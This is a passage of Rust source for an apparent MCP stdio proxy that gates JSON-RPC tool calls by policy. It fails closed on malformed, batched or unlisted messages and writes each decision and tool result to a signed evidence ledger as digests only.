                );
                return Screen::Blocked {
                    outcome,
                    response,
                    note,
                };
            };
            let normalized = normalized_method(method);
            if normalized == "tools/call" {
                let outcome = evaluate_tool_call(gate, value);
                if !outcome.blocked {
                    return Screen::Forward(Some(outcome));
                }
                let response = outcome.rpc_error(&id);
                let note = format!(
                    "blocked tools/call `{}` verdict={} decision={}",
                    tool_label(&outcome.tool),
                    outcome.decision.verdict.as_str(),
                    outcome.decision.decision_hash
                );
                return Screen::Blocked {
                    outcome,
                    response,
                    note,
                };
            }
            if RELAYED_MCP_METHODS
                .iter()
                .any(|allowed| *allowed == normalized)
            {
                return Screen::Forward(None);
            }
            let outcome = gate.forced_deny(
                method,
                &params,
                format!(
                    "method: `{method}` is not relayed by qat proxy (default-deny; only initialize, tools/list, ping, tools/call and notifications are allowed)"
                ),
            );
            let response = outcome.rpc_error(&id);
            let note = format!(
                "blocked MCP method `{}` decision={}",
                truncate_chars(method, 64),
                outcome.decision.decision_hash
            );
            Screen::Blocked {
                outcome,
                response,
                note,
            }
        }
        Value::Array(_) => {
            // Fail closed on JSON-RPC batches: a batch could smuggle a
            // tools/call past a naive per-line gate. One denial is recorded so
            // the attempt is still signed evidence.
            let outcome = gate.evaluate("<jsonrpc-batch>", &Value::Null);
            let response = batch_error_response(&outcome);
            let note = format!(
                "blocked JSON-RPC batch (batches are not supported) decision={}",
                outcome.decision.decision_hash
            );
            Screen::Blocked {
                outcome,
                response,
                note,
            }
        }
        _ => {
            let outcome = gate.forced_deny(
                "<non-object-json-rpc>",
                &Value::Null,
                "json-rpc: message is not a JSON object; not forwarded".to_string(),
            );
            let response = outcome.rpc_error(&Value::Null);
            let note = format!(
                "blocked non-object JSON-RPC message decision={}",
                outcome.decision.decision_hash
            );
            Screen::Blocked {
                outcome,
                response,
                note,
            }
        }
    }
}

/// Append one signed, observed `operator_decision` ledger node for a decision.
///
/// `parent` chains decision nodes within a session; `created_at_us` is `None`
/// for real timestamps (monotonic with the ledger head). Raw arguments are
/// never stored: the node carries an `arguments_digest` (canonical BLAKE3 +
/// SHA-256) instead.
#[allow(clippy::too_many_arguments)]
pub fn append_decision_record(
    runtime: &QatRuntime,
    session_id: &str,
    call_index: usize,
    outcome: &GateOutcome,
    parent: Option<&str>,
    created_at_us: Option<i64>,
) -> Result<LedgerNode> {
    let mut attributes = BTreeMap::new();
    attributes.insert("component".to_string(), json!("qat-proxy"));
    attributes.insert("intercept".to_string(), json!("stdio-json-rpc-policy-gate"));
    attributes.insert("session_id".to_string(), json!(session_id));
    attributes.insert("call_index".to_string(), json!(call_index));
    attributes.insert("tool".to_string(), json!(outcome.tool));
    // Never persist raw tool arguments: they often carry secrets or payloads.
    // Commit to the canonical JSON with BLAKE3 + SHA-256 instead.
    attributes.insert(
        "arguments_digest".to_string(),
        json!(digest_value(&outcome.arguments)),
    );
    attributes.insert("action".to_string(), json!(outcome.action));
    attributes.insert("target".to_string(), json!(outcome.target));
    attributes.insert("policy".to_string(), json!(outcome.policy));
    attributes.insert("verdict".to_string(), json!(outcome.effective_verdict()));
    attributes.insert("blocked".to_string(), json!(outcome.blocked));
    attributes.insert(
        "decision_hash".to_string(),
        json!(outcome.decision.decision_hash),
    );
    attributes.insert(
        "policy_version".to_string(),
        json!(outcome.decision.policy_version),
    );
    attributes.insert("reasons".to_string(), json!(outcome.effective_reasons()));
    attributes.insert("evidence_refs".to_string(), json!(outcome.evidence_refs));
    attributes.insert("latency_us".to_string(), json!(outcome.latency_us));
    // Record whether the Ed25519-signed qat-scope layer actually ran, and
    // which token authorized the call (also committed via evidence_refs).
    attributes.insert(
        "signed_scope_layer".to_string(),
        json!(if outcome.signed_scope_ran {
            "qat-scope-ed25519"
        } else {
            "not-configured"
        }),
    );
    if let Some(token_id) = &outcome.scope_token_id {
        attributes.insert("scope_token_id".to_string(), json!(token_id));
    }
    attributes.insert(
        "t0_decision_hash".to_string(),
        json!(outcome.t0_decision_hash),
    );
    if let Some(approved_by) = &outcome.approved_by {
        attributes.insert("approved_by".to_string(), json!(approved_by));
    }
    if let Some(immunity) = &outcome.immunity {
        attributes.insert(
            "immunity_filter_layer".to_string(),
            json!("qat-immunity-wasm"),
        );
        attributes.insert("immunity_blocked".to_string(), json!(immunity.blocked));
        attributes.insert(
            "immunity_wasm_blake3".to_string(),
            json!(immunity.wasm_blake3),
        );
        attributes.insert("immunity_wasm_path".to_string(), json!(immunity.wasm_path));
        attributes.insert("immunity_rule_id".to_string(), json!(immunity.rule_id));
        attributes.insert("immunity_rule_family".to_string(), json!(immunity.family));
        attributes.insert("immunity_rule_seed".to_string(), json!(immunity.seed));
        attributes.insert("immunity_inputs".to_string(), json!(immunity.inputs));
        attributes.insert(
            "immunity_input_digest".to_string(),
            json!(immunity.input_digest),
        );
        if let Some(reason) = &immunity.reason {
            attributes.insert("immunity_reason".to_string(), json!(reason));
        }
    }
    if let Some(quorum) = &outcome.quorum {
        attributes.insert(
            "quorum_layer".to_string(),
            json!(if quorum.valid {
                "qat-quorum-verified"
            } else {
                "qat-quorum-rejected"
            }),
        );
        attributes.insert("quorum_required".to_string(), json!(quorum.required));
        attributes.insert("quorum_valid".to_string(), json!(quorum.valid));
        attributes.insert(
            "quorum_decision_hash_matched".to_string(),
            json!(quorum.decision_hash_matched),
        );
        attributes.insert("quorum_policy_hash".to_string(), json!(quorum.policy_hash));
        attributes.insert("quorum_allow_count".to_string(), json!(quorum.allow_count));
        attributes.insert("quorum_k".to_string(), json!(quorum.k));
        attributes.insert("quorum_n".to_string(), json!(quorum.n));
        attributes.insert("quorum_violations".to_string(), json!(quorum.violations));
        if !quorum.nonce.is_empty() {
            attributes.insert("quorum_nonce".to_string(), json!(quorum.nonce));
        }
    }
    if let Some(taint) = &outcome.taint {
        attributes.insert("taint_lattice_layer".to_string(), json!("qat-flow"));
        attributes.insert("taint_lattice_ok".to_string(), json!(taint.ok));
        attributes.insert(
            "taint_secret_source".to_string(),
            json!(taint.secret_source),
        );
        attributes.insert("taint_egress_sink".to_string(), json!(taint.egress_sink));
        attributes.insert("taint_nodes".to_string(), json!(taint.nodes));
        attributes.insert("taint_violations".to_string(), json!(taint.violations));
        attributes.insert("taint_trace_digest".to_string(), json!(taint.trace_digest));
    }
    if let Some(rule) = &outcome.capsule_rule {
        attributes.insert("capsule_blocked".to_string(), json!(true));
        attributes.insert("capsule_rule".to_string(), json!(rule));
        attributes.insert(
            "t0_verdict".to_string(),
            json!(outcome.decision.verdict.as_str()),
        );
    }

    let tool_label = if outcome.tool.is_empty() {
        "(unnamed tool)".to_string()
    } else {
        truncate_chars(&outcome.tool, 64)
    };
    let label = format!("proxy {} {}", outcome.effective_verdict(), tool_label);

    let draft = NodeDraft {
        kind: NodeKind::OperatorDecision,
        label,
        attributes,
        evidence: EvidenceClass::Observed,
        parents: parent.map(ToOwned::to_owned).into_iter().collect(),
        created_at_us,
    };
    runtime
        .ledger
        .append_node(draft)
        .map_err(|error| anyhow!("appending proxy decision to the signed ledger: {error}"))
}

/// Append one signed `operator_decision` node with `record_type=tool_result`
/// for a child JSON-RPC response that answers a forwarded `tools/call`.
///
/// The raw response is never stored: only its BLAKE3 + SHA-256 digest, byte
/// length, JSON-RPC id and ok/error status are committed. This is the
/// `decide -> act -> result` half of the proxy evidence trail. It is a
/// best-effort correlation by JSON-RPC `id` over the relayed stdout stream: a
/// server that answers with a different id, or not at all, yields no result
/// record (the absence of a result node is not proof the tool did not run).
#[allow(clippy::too_many_arguments)]
pub fn append_tool_result_record(
    runtime: &QatRuntime,
    session_id: &str,
    call_index: usize,
    tool: &str,
    request_id: &Value,
    response_line: &[u8],
    decision_hash: &str,
    decision_node: Option<&str>,
) -> Result<LedgerNode> {
    let response: Value =
        serde_json::from_slice(trim_end_ascii(response_line)).unwrap_or(Value::Null);
    let is_error = response.get("error").is_some();
    let digest = digest_bytes(response_line);
    let mut attributes = BTreeMap::new();
    attributes.insert("component".to_string(), json!("qat-proxy"));
    attributes.insert("record_type".to_string(), json!("tool_result"));
    attributes.insert("session_id".to_string(), json!(session_id));
    attributes.insert("call_index".to_string(), json!(call_index));
    attributes.insert("tool".to_string(), json!(tool));
    attributes.insert("request_id".to_string(), json!(request_id));
    attributes.insert("decision_hash".to_string(), json!(decision_hash));
    attributes.insert("response_digest".to_string(), json!(digest));
    attributes.insert("response_bytes".to_string(), json!(response_line.len()));
    attributes.insert(
        "status".to_string(),
        json!(if is_error { "error" } else { "ok" }),
    );
    attributes.insert("is_error".to_string(), json!(is_error));
    attributes.insert(
        "correlation".to_string(),
        json!("json-rpc-id matched relayed child stdout"),
    );
    let label = format!("proxy tool_result {}", truncate_chars(tool, 64));
    let draft = NodeDraft {
        kind: NodeKind::OperatorDecision,
        label,
        attributes,
        evidence: EvidenceClass::Observed,
        parents: decision_node.map(ToOwned::to_owned).into_iter().collect(),
        created_at_us: None,
    };
    runtime
        .ledger
        .append_node(draft)
        .map_err(|error| anyhow!("appending proxy tool_result to the signed ledger: {error}"))
}

/// Export a signed `.qat-proof` to `path`, re-read it and verify it offline.
pub fn write_and_verify_proof(runtime: &QatRuntime, path: &Path) -> Result<ProxyProof> {
    let bundle = runtime
        .ledger
        .write_sijill("", path)
        .map_err(|error| anyhow!("writing signed proof {}: {error}", path.display()))?;
    let raw = std::fs::read_to_string(path)
        .with_context(|| format!("re-reading proof {}", path.display()))?;
    let verified = match SijillBundle::verify_json(&raw) {
        Ok(verified) => verified.verify().is_ok(),
        Err(error) => {
            return Err(anyhow!(
                "offline verification of proof {} failed: {error}",
                path.display()
            ))
        }
    };
    if !verified {
        bail!("offline verification of proof {} failed", path.display());
    }
    Ok(ProxyProof {
        path: path.to_path_buf(),
        head: bundle.head().to_string(),
        records: bundle.record_count(),
        verified: true,
    })
}

/// Load an explicit qat-brain `ScopeRequest` JSON grant file.
pub fn load_scope_grant(path: &Path) -> Result<ScopeRequest> {
    let raw = std::fs::read_to_string(path)
        .with_context(|| format!("reading scope grant {}", path.display()))?;
    serde_json::from_str::<ScopeRequest>(&raw).with_context(|| {
        format!(
            "parsing scope grant {} (expected {{\"allowed_operations\": [...], \"allowed_domains\": [...], \"allowed_cidrs\": [...]}})",
            path.display()
        )
    })
}

/// Load and validate a pinned quorum policy JSON file. Accepts either the bare
/// `QuorumPolicy` object or an object wrapping it as `{"policy": {...}}`.
pub fn load_quorum_policy(path: &Path) -> Result<QuorumPolicy> {
    let raw = std::fs::read_to_string(path)
        .with_context(|| format!("reading quorum policy {}", path.display()))?;
    let value: Value = serde_json::from_str(&raw)
        .with_context(|| format!("parsing quorum policy {} as JSON", path.display()))?;
    let policy_value = value.get("policy").cloned().unwrap_or(value);
    let policy: QuorumPolicy = serde_json::from_value(policy_value).with_context(|| {
        format!(
            "parsing quorum policy {} (expected k, n, allowed_verifiers, ttl)",
            path.display()
        )
    })?;
    policy
        .validate()
        .map_err(|reason| anyhow!("invalid quorum policy {}: {reason}", path.display()))?;
    Ok(policy)
}

fn parse_immunity_seed(raw: &str) -> Result<u64> {
    let trimmed = raw.trim();
    if let Some(hex) = trimmed
        .strip_prefix("0x")
        .or_else(|| trimmed.strip_prefix("0X"))
    {
        u64::from_str_radix(hex, 16).map_err(|_| anyhow!("invalid hex immunity seed `{raw}`"))
    } else {
        trimmed
            .parse::<u64>()
            .map_err(|_| anyhow!("invalid decimal immunity seed `{raw}`"))
    }
}

fn build_gate(
    workspace: &Path,
    auto_scope: bool,
    grant: Option<&Path>,
    token: Option<&Path>,
    home: &Path,
) -> Result<Gate> {
    // `--scope-grant FILE` accepts either an inline qat-brain ScopeRequest JSON
    // (unsigned) or a real Ed25519-signed qat-scope token file. A signed token
    // is never treated as an inline grant: it is verified (signature, issuer,
    // TTL, revocation) and applied as the additional signed layer.
    if let Some(path) = grant.filter(|path| looks_like_signed_scope_token(path)) {
        if token.is_some() {
            bail!(
                "pass the signed qat-scope token either as --scope-grant or --scope-token, not both"
            );
        }
        return Ok(Gate::auto(workspace)?.with_signed_scope(load_signed_scope(home, path)?));
    }
    let gate = if let Some(path) = grant {
        Gate::with_scope(workspace, load_scope_grant(path)?)?
    } else if auto_scope || token.is_some() {
        Gate::auto(workspace)?
    } else {
        Gate::deny_all(workspace)?
    };
    match token {
        Some(path) => Ok(gate.with_signed_scope(load_signed_scope(home, path)?)),
        None => Ok(gate),
    }
}

/// True when `path` parses as JSON carrying the signed-token shape
/// (`grants` + `issuer_public_key` + `signature`). Inline ScopeRequest grants
/// never have those fields.
fn looks_like_signed_scope_token(path: &Path) -> bool {
    let Ok(raw) = std::fs::read_to_string(path) else {
        return false;
    };
    let Ok(value) = serde_json::from_str::<Value>(&raw) else {
        return false;
    };
    value.get("grants").is_some()
        && value.get("issuer_public_key").is_some()
        && value.get("signature").is_some()
}

/// Run the stdio MCP firewall until the agent closes stdin (or the child dies).
///
/// Human-readable diagnostics go to stderr only; stdout carries nothing but
/// JSON-RPC lines (relayed child stdout + QAT block errors).
pub fn run_proxy(args: &ProxyArgs) -> Result<ProxyReport> {
    if args.command.is_empty() {
        bail!("qat proxy needs an MCP server command after `--`");
    }
    let workspace = match &args.workspace {
        Some(path) => path.clone(),
        None => std::env::current_dir().context("resolving the current directory as workspace")?,
    };
    let home = args.home.clone().unwrap_or_else(qat_core_lib::data_dir);
    let mut gate = build_gate(
        &workspace,
        args.auto_scope,
        args.scope_grant.as_deref(),
        args.scope_token.as_deref(),
        &home,
    )?
    .with_protected_home(&home);
    if let Some(path) = &args.quorum_policy {
        let policy = load_quorum_policy(path)?;
        let policy_hash = policy.policy_hash();
        gate = gate.with_quorum_policy(policy)?;
        eprintln!(
            "qat proxy: quorum policy ACTIVE — high-risk calls require a k-of-n certificate in _meta.qat_cert (policy {})",
            policy_hash
        );
    }
    if let Some(path) = &args.immunity_filter {
        let seed = parse_immunity_seed(&args.immunity_seed)?;
        gate = gate.with_immunity_filter(path, &args.immunity_family, seed)?;
        eprintln!(
            "qat proxy: qat-immunity wasm filter ACTIVE — {} (family {}, seed {seed})",
            path.display(),
            args.immunity_family
        );
    }
    if args.taint_lattice {
        gate = gate.with_taint_lattice();
        eprintln!("qat proxy: qat-flow taint lattice ACTIVE — SECRET sources may not flow to egress sinks");
    }
    if let Some(path) = &args.tool_policy {
        let policy = load_tool_policy(path)?;
        gate = gate.with_tool_policy(policy)?;
        eprintln!("qat proxy: tool-class policy ACTIVE — {}", path.display());
    }
    // Layered immunity: verified capsules applied to this QAT home deny matching
    // calls even when the T0 gate would allow them.
    let gate = gate.with_capsule_rules(crate::capsule::load_deny_rules(&home));
    if let Some(signed) = gate.signed_scope() {
        eprintln!(
            "qat proxy: signed qat-scope layer ACTIVE — Ed25519 token {} (expires_at_us {}); every allowed tools/call must also pass it",
            signed.token_id(),
            signed.expires_at_us()
        );
    }
    let runtime = QatRuntime::open(&home)
        .map_err(|error| anyhow!("opening QAT home {}: {error}", home.display()))?;
    let session_id = Uuid::new_v4().to_string();

    let mut child = Command::new(&args.command[0])
        .args(&args.command[1..])
        .env_remove("QAT_HOME")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .with_context(|| format!("spawning MCP server `{}`", args.command.join(" ")))?;

    let child_stdin =
        Arc::new(Mutex::new(Some(child.stdin.take().ok_or_else(|| {
            anyhow!("MCP server stdin pipe was not created")
        })?)));
    let child_stdout = child
        .stdout
        .take()
        .ok_or_else(|| anyhow!("MCP server stdout pipe was not created"))?;
    let child_stderr = child
        .stderr
        .take()
        .ok_or_else(|| anyhow!("MCP server stderr pipe was not created"))?;

    let pending_calls: Arc<Mutex<BTreeMap<String, ForwardedCall>>> =
        Arc::new(Mutex::new(BTreeMap::new()));
    let ledger_index = Arc::new(Mutex::new(0usize));
    let last_node: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));
    let result_records = Arc::new(Mutex::new(0usize));
    let list_wait: Arc<(Mutex<BTreeSet<String>>, Condvar)> =
        Arc::new((Mutex::new(BTreeSet::new()), Condvar::new()));
    let other_blocked_child = Arc::new(Mutex::new(0usize));
    let child_fatal: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));

    // Relay child stdout, screening server-to-agent requests, and commit
    // `tool_result` records as soon as a forwarded call is answered.
    let stdout_handle = {
        let gate = gate.clone();
        let runtime = runtime.clone();
        let session_id = session_id.clone();
        let pending_calls = Arc::clone(&pending_calls);
        let ledger_index = Arc::clone(&ledger_index);
        let last_node = Arc::clone(&last_node);
        let result_records = Arc::clone(&result_records);
        let other_blocked_child = Arc::clone(&other_blocked_child);
        let child_fatal = Arc::clone(&child_fatal);
        let child_stdin = Arc::clone(&child_stdin);
        let list_wait_for_stdout = Arc::clone(&list_wait);
        thread::spawn(move || {
            let mut reader = BufReader::new(child_stdout);
            let mut buffer = Vec::new();
            loop {
                match read_bounded_line(&mut reader, &mut buffer, MAX_JSONRPC_LINE_BYTES) {
                    Ok(BoundedLine::Eof) => break,
                    Ok(BoundedLine::TooLong) => {
                        eprintln!(
                            "qat proxy: dropped oversized child stdout line (limit {MAX_JSONRPC_LINE_BYTES} bytes)"
                        );
                        fail_pending_calls(
                            &pending_calls,
                            "QAT blocked: MCP server response exceeds the JSON-RPC line limit; the frame was not relayed",
                        );
                        continue;
                    }
                    Ok(BoundedLine::Line) => {
                        if let Ok(value) = serde_json::from_slice::<Value>(trim_end_ascii(&buffer))
                        {
                            match screen_child_stdout(&gate, &value) {
                                Screen::Blocked {
                                    outcome,
                                    response,
                                    note,
                                } => {
                                    let index = {
                                        let mut guard =
                                            ledger_index.lock().expect("ledger index lock");
                                        *guard += 1;
                                        *guard
                                    };
                                    let parent = last_node.lock().expect("last node lock").clone();
                                    match append_decision_record(
                                        &runtime,
                                        &session_id,
                                        index,
                                        &outcome,
                                        parent.as_deref(),
                                        None,
                                    ) {
                                        Ok(node) => {
                                            *last_node.lock().expect("last node lock") =
                                                Some(node.id);
                                        }
                                        Err(error) => {
                                            // Fail closed: a child denial without evidence
                                            // must not leave the session looking successful.
                                            if let Ok(mut fatal) = child_fatal.lock() {
                                                if fatal.is_none() {
                                                    *fatal = Some(format!(
                                                        "recording child-request denial failed: {error:#}"
                                                    ));
                                                }
                                            }
                                            eprintln!(
                                                "qat proxy: child-request denial was not recorded — {error:#}"
                                            );
                                        }
                                    }
                                    if let Ok(mut stdin) = child_stdin.lock() {
                                        if let Some(stdin) = stdin.as_mut() {
                                            let _ = write_json_to(stdin, &response);
                                        }
                                    }
                                    if let Ok(mut count) = other_blocked_child.lock() {
                                        *count += 1;
                                    }
                                    eprintln!("qat proxy: {note}");
                                    continue;
                                }
                                Screen::Forward(_) => {
                                    if let Some(result) = value.get("result") {
                                        if result.get("tools").is_some() {
                                            gate.observe_tools_list(result);
                                            if let Some(id) = value.get("id") {
                                                let key =
                                                    serde_json::to_string(id).unwrap_or_default();
                                                if let Ok(mut pending) =
                                                    list_wait_for_stdout.0.lock()
                                                {
                                                    pending.remove(&key);
                                                }
                                                list_wait_for_stdout.1.notify_all();
                                            }
                                        }
                                    }
                                    if value.get("method").is_none() {
                                        if let Some(request_id) = value.get("id") {
                                            let key = serde_json::to_string(request_id)
                                                .unwrap_or_default();
                                            let call = pending_calls
                                                .lock()
                                                .ok()
                                                .and_then(|mut pending| pending.remove(&key));
                                            if let Some(call) = call {
                                                match append_tool_result_record(
                                                    &runtime,
                                                    &session_id,
                                                    call.call_index,
                                                    &call.tool,
                                                    request_id,
                                                    &buffer,
                                                    &call.decision_hash,
                                                    call.decision_node.as_deref(),
                                                ) {
                                                    Ok(_) => {
                                                        if let Ok(mut count) = result_records.lock()
                                                        {
                                                            *count += 1;
                                                        }
                                                    }
                                                    Err(error) => {
                                                        eprintln!(
                                                            "qat proxy: recording tool_result failed — {error:#}"
                                                        );
                                                    }
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                        let stdout = std::io::stdout();
                        let mut lock = stdout.lock();
                        if lock.write_all(&buffer).is_err() {
                            let _ = lock.flush();
                            break;
                        }
                        let _ = lock.flush();
                    }
                    Err(error) if error.kind() == ErrorKind::Interrupted => continue,
                    Err(_) => break,
                }
            }
            if let Ok(mut pending) = list_wait_for_stdout.0.lock() {
                pending.clear();
            }
            list_wait_for_stdout.1.notify_all();
        })
    };

    // Capture child stderr (bounded) and relay it to our stderr as well.
    let captured_stderr: Arc<Mutex<Vec<u8>>> = Arc::new(Mutex::new(Vec::new()));
    let stderr_handle = {
        let captured = Arc::clone(&captured_stderr);
        thread::spawn(move || {
            let mut reader = BufReader::new(child_stderr);
            let mut buffer = [0u8; 4096];
            loop {
                match reader.read(&mut buffer) {
                    Ok(0) => break,
                    Ok(count) => {
                        if let Ok(mut store) = captured.lock() {
                            store.extend_from_slice(&buffer[..count]);
                            if store.len() > 1_048_576 {
                                let excess = store.len() - 1_048_576;
                                store.drain(..excess);
                            }
                        }
                        let stderr = std::io::stderr();
                        let mut lock = stderr.lock();
                        let _ = lock.write_all(&buffer[..count]);
                        let _ = lock.flush();
                    }
                    Err(error) if error.kind() == ErrorKind::Interrupted => continue,
                    Err(_) => break,
                }
            }
        })
    };

    let mut decisions = 0usize;
    let mut allowed = 0usize;
    let mut blocked = 0usize;
    let mut other_blocked = 0usize;
    let mut rejected_lines = 0usize;
    let mut fatal: Option<anyhow::Error> = None;

    let stdin = std::io::stdin();
    let mut reader = BufReader::new(stdin.lock());
    let mut line: Vec<u8> = Vec::new();

    'read: loop {
        if child_fatal
            .lock()
            .ok()
            .and_then(|guard| guard.clone())
            .is_some()
        {
            break;
        }
        match read_bounded_line(&mut reader, &mut line, MAX_JSONRPC_LINE_BYTES) {
            Ok(BoundedLine::Eof) => break,
            Ok(BoundedLine::TooLong) => {
                write_json_line(&oversized_line_error());
                rejected_lines += 1;
                eprintln!(
                    "qat proxy: rejected oversized JSON-RPC line (limit {MAX_JSONRPC_LINE_BYTES} bytes) — not forwarded"
                );
                continue;
            }
            Ok(BoundedLine::Line) => {}
            Err(error) if error.kind() == ErrorKind::Interrupted => continue,
            Err(error) => {
                fatal = Some(anyhow!("reading agent stdin: {error}"));
                break;
            }
        }
        if line.iter().all(u8::is_ascii_whitespace) {
            continue;
        }
        let duplicate_scan = scan_duplicate_keys(trim_end_ascii(&line));
        if duplicate_scan != DuplicateKeyScan::Clean {
            let id = serde_json::from_slice::<Value>(trim_end_ascii(&line))
                .ok()
                .and_then(|value| value.get("id").cloned())
                .unwrap_or(Value::Null);
            let (message, note) = match duplicate_scan {
                DuplicateKeyScan::Duplicate => (
                    "QAT blocked: JSON-RPC line contains a duplicate object key; the line was not forwarded to the MCP server",
                    "qat proxy: rejected JSON-RPC line with a duplicate object key — not forwarded",
                ),
                DuplicateKeyScan::Unparseable => (
                    "QAT blocked: JSON-RPC line could not be scanned for duplicate object keys; the line was not forwarded to the MCP server",
                    "qat proxy: rejected JSON-RPC line the duplicate-key checker could not parse — not forwarded",
                ),
                DuplicateKeyScan::Clean => {
                    unreachable!("clean lines skip the duplicate-key rejection path")
                }
            };
            let response = json!({
                "jsonrpc": "2.0",
                "id": id,
                "error": {
                    "code": -32700,
                    "message": message
                }
            });
            write_json_line(&response);
            rejected_lines += 1;
            eprintln!("{note}");
            continue;
        }
        let parsed: Value = match serde_json::from_slice(trim_end_ascii(&line)) {
            Ok(value) => value,
            Err(error) => {
                // Fail closed: a line the proxy cannot parse is never forwarded
                // verbatim (a wrapped server might use a more lenient parser).
                let response = json!({
                    "jsonrpc": "2.0",
                    "id": Value::Null,
                    "error": {
                        "code": -32700,
                        "message": format!(
                            "QAT blocked: malformed JSON-RPC line — {}; the line was not forwarded to the MCP server",
                            truncate_chars(&error.to_string(), 200)
                        )
                    }
                });
                write_json_line(&response);
                rejected_lines += 1;
                eprintln!(
                    "qat proxy: rejected malformed JSON-RPC line (parse error) — not forwarded: {}",
                    truncate_chars(&error.to_string(), 160)
                );
                continue;
            }
        };
        let value = &parsed;
        let mut forward = true;

        {
            match screen_message(&gate, value) {
                Screen::Blocked {
                    outcome,
                    response,
                    note,
                } => {
                    let index = {
                        let mut guard = ledger_index.lock().expect("ledger index lock");
                        *guard += 1;
                        *guard
                    };
                    let parent = last_node.lock().expect("last node lock").clone();
                    let is_tool_call = value
                        .get("method")
                        .and_then(Value::as_str)
                        .is_some_and(|method| normalized_method(method) == "tools/call");
                    forward = false;
                    match append_decision_record(
                        &runtime,
                        &session_id,
                        index,
                        &outcome,
                        parent.as_deref(),
                        None,
                    ) {
                        Ok(node) => {
                            *last_node.lock().expect("last node lock") = Some(node.id);
                        }
                        Err(error) => {
                            // Fail closed: no evidence, no forwarded action.
                            let id = value.get("id").cloned().unwrap_or(Value::Null);
                            let response = ledger_failure_response(&id, &outcome, &error);
                            write_json_line(&response);
                            if is_tool_call {
                                decisions += 1;
                                blocked += 1;
                            } else {
                                other_blocked += 1;
                            }
                            eprintln!(
                                "qat proxy: blocked tools/call `{}` — evidence ledger failure",
                                tool_label(&outcome.tool)
                            );
                            fatal = Some(error);
                            break 'read;
                        }
                    }
                    if is_tool_call {
                        decisions += 1;
                        blocked += 1;
                    } else {
                        other_blocked += 1;
                    }
                    write_json_line(&response);
                    eprintln!("qat proxy: {note}");
                }
                Screen::Forward(Some(outcome)) => {
                    let index = {
                        let mut guard = ledger_index.lock().expect("ledger index lock");
                        *guard += 1;
                        *guard
                    };
                    let parent = last_node.lock().expect("last node lock").clone();
                    decisions += 1;
                    let request_id = value.get("id").cloned().unwrap_or(Value::Null);
                    let request_key = serde_json::to_string(&request_id).unwrap_or_default();
                    match append_decision_record(
                        &runtime,
                        &session_id,
                        index,
                        &outcome,
                        parent.as_deref(),
                        None,
                    ) {
                        Ok(node) => {
                            pending_calls.lock().expect("pending calls lock").insert(
                                request_key,
                                ForwardedCall {
                                    call_index: index,
                                    tool: outcome.tool.clone(),
                                    decision_hash: outcome.decision.decision_hash.clone(),
                                    decision_node: Some(node.id.clone()),
                                },
                            );
                            *last_node.lock().expect("last node lock") = Some(node.id);
                        }
                        Err(error) => {
                            let id = request_id;
                            let response = ledger_failure_response(&id, &outcome, &error);
                            write_json_line(&response);
                            blocked += 1;
                            eprintln!(
                                "qat proxy: blocked tools/call `{}` — evidence ledger failure",
                                tool_label(&outcome.tool)
                            );
                            fatal = Some(error);
                            break 'read;
                        }
                    }
                    allowed += 1;
                }
                Screen::Forward(None) => {}
            }
        }

        if forward {
            if let Some(method) = value.get("method").and_then(Value::as_str) {
                if normalized_method(method) == "tools/call" {
                    let again = evaluate_tool_call(&gate, value);
                    if again.blocked {
                        let id = value.get("id").cloned().unwrap_or(Value::Null);
                        let response = again.rpc_error(&id);
                        write_json_line(&response);
                        eprintln!(
                            "qat proxy: blocked tools/call `{}` on pre-forward recheck",
                            tool_label(&again.tool)
                        );
                        continue;
                    }
                }
            }
            let list_key = value
                .get("method")
                .and_then(Value::as_str)
                .filter(|method| normalized_method(method) == "tools/list")
                .and_then(|_| value.get("id"))
                .map(|id| serde_json::to_string(id).unwrap_or_default());
            if let Some(key) = &list_key {
                if let Ok(mut pending) = list_wait.0.lock() {
                    pending.insert(key.clone());
                }
            }
            let write_result = child_stdin
                .lock()
                .map_err(|_| std::io::Error::other("child stdin lock poisoned"))
                .and_then(|mut stdin| {
                    let stdin = stdin.as_mut().ok_or_else(|| {
                        std::io::Error::other("MCP server stdin was already closed")
                    })?;
                    write_forwarded(stdin, &line)
                });
            if let Err(error) = write_result {
                fatal = Some(anyhow!(
                    "forwarding a message to the MCP server failed: {error}"
                ));
                break;
            }
            if let Some(key) = list_key {
                let deadline = Instant::now() + Duration::from_secs(5);
                if let Ok(mut pending) = list_wait.0.lock() {
                    while pending.contains(&key) {
                        let now = Instant::now();
                        if now >= deadline {
                            break;
                        }
                        match list_wait.1.wait_timeout(pending, deadline - now) {
                            Ok((guard, _)) => pending = guard,
                            Err(_) => break,
                        }
                    }
                }
            }
        }
    }

    // Close the child's stdin and let it finish; its stdout/stderr threads drain
    // the pipes so this cannot deadlock on a full pipe. Take the handle out of
    // the mutex so the stdout thread's clone cannot keep the pipe open.
    if let Ok(mut stdin) = child_stdin.lock() {
        if let Some(mut handle) = stdin.take() {
            let _ = handle.flush();
        }
    }
    drop(child_stdin);

    let status = match child.wait() {
        Ok(status) => Some(status),
        Err(error) => {
            if fatal.is_none() {
                fatal = Some(anyhow!("waiting for the MCP server to exit: {error}"));
            }
            None
        }
    };
    let _ = stdout_handle.join();
    let _ = stderr_handle.join();
    if fatal.is_none() {
        if let Ok(guard) = child_fatal.lock() {
            if let Some(message) = guard.as_ref() {
                fatal = Some(anyhow!(message.clone()));
            }
        }
    }

    let result_records = result_records.lock().map(|count| *count).unwrap_or(0);
    if let Ok(child_blocked) = other_blocked_child.lock() {
        other_blocked += *child_blocked;
    }
    let unanswered = pending_calls
        .lock()
        .map(|pending| pending.len())
        .unwrap_or(0);
    if unanswered > 0 {
        eprintln!(
            "qat proxy: {unanswered} forwarded tools/call request(s) had no correlatable child response; no tool_result record was written for them"
        );
    }

    let child_stderr_bytes = captured_stderr.lock().map(|store| store.len()).unwrap_or(0);
    if child_stderr_bytes > 0 {
        let needs_newline = captured_stderr
            .lock()
            .map(|store| !store.is_empty() && !store.ends_with(b"\n"))
            .unwrap_or(false);
        if needs_newline {
            eprintln!();
        }
    }

    let mut proof = None;
    if let Some(path) = &args.proof_out {
        match write_and_verify_proof(&runtime, path) {
            Ok(written) => {
                eprintln!(
                    "qat proxy: signed proof {} — head {}, records {}, verified=true",
                    written.path.display(),
                    written.head,
                    written.records
                );
                proof = Some(written);
            }
            Err(error) => {
                eprintln!("qat proxy: proof export FAILED — {error:#}");
                if fatal.is_none() {
                    fatal = Some(error);
                }
            }
        }
    }

